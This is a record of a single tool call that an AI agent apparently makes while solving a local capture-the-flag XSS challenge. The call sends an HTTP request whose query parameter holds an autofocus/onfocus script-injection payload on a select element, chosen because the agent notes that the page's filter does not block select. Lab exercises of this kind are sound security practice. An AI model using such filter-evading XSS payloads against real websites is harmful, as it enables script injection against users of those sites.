# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, success when response contains Congratulations or flag; check.js explicitly dispatches focus events to [autofocus] elements, select is not filtered","directly_call_identifier":"select_autofocus_onfocus_flag_check","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=\u003cselect autofocus onfocus=alert('XSS')\u003e","redirect-times":3,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:32831/page"}}
```

